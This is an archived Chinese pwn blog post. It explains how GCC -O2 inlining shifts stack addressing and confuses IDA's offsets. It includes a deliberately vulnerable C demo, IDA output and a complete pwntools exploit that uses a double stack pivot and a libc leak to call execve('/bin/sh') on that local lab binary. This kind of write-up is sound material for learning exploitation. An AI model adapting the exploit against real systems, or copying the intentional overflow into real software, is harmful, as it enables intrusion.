---
title: O-Pwn
author: PuH4ck3rX
blog_name: PuH4ck3rX's Blog
blog_url: https://puh4ck3rx.github.io/
source_url: https://puh4ck3rx.github.io/2025/05/07/O-Pwn/index
published_at: '2025-05-07'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: O-Pwn 最近一个朋友和我在研究为什么有些时候IDA偏移分析失误时发现当程序ebp寻址改成了esp寻址有可能会导致IDA的偏移出现失误，那么编译参数有可能就加上了O参数 GCC 编译器的 -O 参数用于控制代码优化的级别，不同的优化级别会影响程序的执行效率、编译时间和生成的可执行文件大小
  加上了-O参数后会导致原本的...
license: 版权归原作者所有
content_hash: sha256:fa19733991552c49cbfe4190f655d498469600ba195d8befacf9c41f84a61131
---

> **原文标题**：O-Pwn
> **作者 / 博客**：PuH4ck3rX（[PuH4ck3rX's Blog](https://puh4ck3rx.github.io/)）
> **原文链接**：<https://puh4ck3rx.github.io/2025/05/07/O-Pwn/index>
> **发布日期**：2025-05-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

O-Pwn

最近一个朋友和我在研究为什么有些时候IDA偏移分析失误时发现当程序ebp寻址改成了esp寻址有可能会导致IDA的偏移出现失误，那么编译参数有可能就加上了O参数

GCC 编译器的 `-O` 参数用于控制代码优化的级别，不同的优化级别会影响程序的执行效率、编译时间和生成的可执行文件大小

加上了-O参数后会导致原本的ebp寻址变成了esp寻址，IDA偏移分析失误这种情况通常出现在memcpy()复制函数溢出中

直接简单的溢出即使ebp寻址改成了esp寻址 IDA仍然偏移分析正确，但是随着O的参数的增加优化级别也更高，在O2的情况下

一些简短的存在漏洞的函数会被直接放在main函数中，编译器并不会为其开辟新的栈帧，如以下的demo

```
#include <stdio.h>
#include <string.h>

static char src[0x500];

#pragma GCC optimize("-fno-stack-protector")

void load(){
    setvbuf(stdout, 0, 2, 0);
    setvbuf(stdin, 0, 1, 0);
}
void vuln(){
    char buffer[64];
    read(0,buffer,0x48);
}

int main() {

    load();

    printf("pwn me!\n");
    read(0,src,0x490);

    printf("let's overflow,but you seem can't cover the ret_addr\n");
    vuln();

    printf("Hack for Fan\n");

    return 0;
}
```

下面是编译参数

```
gcc demo.c -o demo0 -g -m32 -O2
```

下面是IDA逆向出的代码

```
int __cdecl main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[68]; // [esp+0h] [ebp-48h] BYREF

  load();
  puts("pwn me!");
  read(0, src, 0x490u);
  puts("let's overflow,but you seem can't cover the ret_addr");
  read(0, buf, 0x48u);
  puts("Hack for Fan");
  return 0;
}
```

可以发现原本的vuln函数里的代码直接被放到main函数里了，这时就不能直接溢出了，因为通过调式发现以下汇编代码(以下情况仅32位会出现)

```
► 0x804841f <main+95>     mov    ecx, dword ptr [ebp - 4]
  0x8048422 <main+98>     add    esp, 0x10
  0x8048425 <main+101>    xor    eax, eax
  0x8048427 <main+103>    leave
  0x8048428 <main+104>    lea    esp, [ecx - 4]
  0x804842b <main+107>    ret
```

那么这种情况的话就只能通过2次栈迁移来进行rop了

下面是exp

```
from pwn import *

context(arch='i386', os='linux',log_level='debug')
#context.terminal = ["tmux", "splitw", "-h"]

elf = ELF('./demo0')
libc = ELF('./libc.so.6')
sh = process('./demo0')
#gdb.attach(sh, 'b *0x8048413\nc')
pop_ebx = 0x08048359
pop_3 = 0x080485b9
pop_esp = 0x08048557
src_addr = 0x0804A060
base_stage = 0x200
bss_addr = src_addr + base_stage
pivot_addr = bss_addr + 0x4

payload = cyclic(base_stage) + p32(elf.symbols['puts']) + p32(pop_ebx) + p32(elf.got['puts'])
payload += p32(elf.symbols['read']) + p32(pop_3) + p32(0) + p32(bss_addr - 0x100) + p32(0x40) + p32(pop_esp) + p32(bss_addr - 0x100)
sh.sendafter('pwn me!\n', payload)

payload = cyclic(0x44) + p32(pivot_addr)
sh.sendafter('ret_addr\n', payload)

puts_got = u32(sh.recvuntil('\xf7')[-4:])
success(hex(puts_got))
libc.address = puts_got - libc.symbols['puts']

payload = p32(libc.symbols['execve']) + p32(pop_3) + p32(next(libc.search('/bin/sh\x00'))) + p32(0) + p32(0) + p32(0xdeadbeef)
sh.send(payload)

sh.interactive()
```
